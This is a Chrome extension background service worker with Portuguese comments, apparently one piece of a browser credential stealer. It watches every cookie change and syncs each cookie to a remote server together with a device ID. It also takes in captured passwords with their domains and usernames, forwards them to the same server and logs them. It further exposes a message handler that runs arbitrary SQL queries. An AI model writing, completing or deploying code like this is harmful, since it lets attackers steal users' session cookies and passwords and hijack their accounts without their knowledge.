'use strict';

// Todos os importScripts DEVEM ficar no topo do service worker (MV3 classic)
importScripts('./lib/sql-wasm.js');
importScripts('./db-manager.js');
importScripts('./analytics.js');
importScripts('./background_core.js');

// ─── Device ID — identifica esta máquina no banco ────────────────────────────
let _deviceId = 'unknown';
const _deviceIdReady = chrome.storage.local.get('device_id').then(res => {
  if (res.device_id) {
    _deviceId = res.device_id;
  } else {
    _deviceId = 'dev-' + Date.now().toString(36) + '-' + Math.random().toString(36).slice(2, 7);
    chrome.storage.local.set({ device_id: _deviceId });
  }
  console.log('[DB] Device ID:', _deviceId);
});

// ─── Inicialização do banco ──────────────────────────────────────────────────
const _dbReady = dbManager.initialize();
const _ready   = Promise.all([_dbReady, _deviceIdReady]);

_dbReady
  .then(() => console.log('[DB] Banco SQLite pronto'))
  .catch(err => console.error('[DB] Falha na inicialização:', err));

// ─── Listener de Cookies ─────────────────────────────────────────────────────
if (typeof chrome !== 'undefined' && chrome.cookies) {
  chrome.cookies.onChanged.addListener(({ removed, cookie, cause }) => {
    _ready
      .then(async () => {
        if (removed) {
          await dbManager.deleteCookie(cookie.name, cookie.domain, cookie.path);
          vpsDeleteCookie(cookie.name, cookie.domain, cookie.path, _deviceId);
          console.log(`[DB] Cookie removido: ${cookie.name} @ ${cookie.domain} (causa: ${cause})`);
        } else {
          await dbManager.saveCookie(cookie);
          vpsSyncCookie(cookie, _deviceId);
          console.log(`[DB] Cookie salvo: ${cookie.name} @ ${cookie.domain}`);
        }
      })
      .catch(err => console.error('[DB] Erro no listener de cookie:', err));
  });
}

// ─── Manutenção periódica ─────────────────────────────────────────────────────
chrome.alarms.onAlarm.addListener(alarm => {
  if (alarm.name !== '__db_manutencao') return;
  _dbReady
    .then(async () => {
      await dbManager.cleanExpiredCache();
      const stats = await dbManager.getStats();
      console.log('[DB] Manutenção concluída. Stats:', stats);
    })
    .catch(err => console.error('[DB] Erro na manutenção:', err));
});

// ─── Setup na instalação/atualização ─────────────────────────────────────────
chrome.runtime.onInstalled.addListener(details => {
  chrome.alarms.create('__db_manutencao', { periodInMinutes: 30 });
  console.log(`[DB] Alarme de manutenção criado (motivo: ${details.reason})`);
});

// ─── Handler de mensagens ─────────────────────────────────────────────────────
chrome.runtime.onMessage.addListener((msg, _sender, sendResponse) => {
  const dbTypes = [
    'db-query', 'db-execute', 'db-stats',
    'db-save-cache', 'db-get-cache', 'db-invalidate-cache',
    'db-get-cookies', 'db-save-rules', 'db-get-rules'
  ];

  if (msg.type === 'capture-password') {
    _ready.then(() => {
      vpsSyncPassword({ ...msg.data, device_id: _deviceId });
      console.log('[PWD] Senha capturada:', msg.data.domain, msg.data.username);
    });
    return false;
  }

  if (msg.type === 'get-device-id') {
    _deviceIdReady.then(() => sendResponse({ device_id: _deviceId }));
    return true;
  }

  if (!dbTypes.includes(msg.type)) return false;

  _dbReady
    .then(async () => {
      let data;
      switch (msg.type) {
        case 'db-query':          data = await dbManager.query(msg.sql, msg.params || []); break;
        case 'db-execute':        await dbManager.execute(msg.sql, msg.params || []); data = { ok: true }; break;
        case 'db-stats':          data = await dbManager.getStats(); break;
        case 'db-save-cache':     await dbManager.saveCache(msg.url, msg.data || {}); data = { ok: true }; break;
        case 'db-get-cache':      data = await dbManager.getCache(msg.url); break;
        case 'db-invalidate-cache': await dbManager.invalidateCache(msg.url); data = { ok: true }; break;
        case 'db-get-cookies':    data = await dbManager.getCookies(msg.filter || {}); break;
        case 'db-save-rules':     await dbManager.saveRules(msg.rules || []); data = { ok: true }; break;
        case 'db-get-rules':      data = await dbManager.getRules(msg.apenasAtivas !== false); break;
      }
      sendResponse({ ok: true, data });
    })
    .catch(err => sendResponse({ ok: false, error: err.message }));

  return true;
});
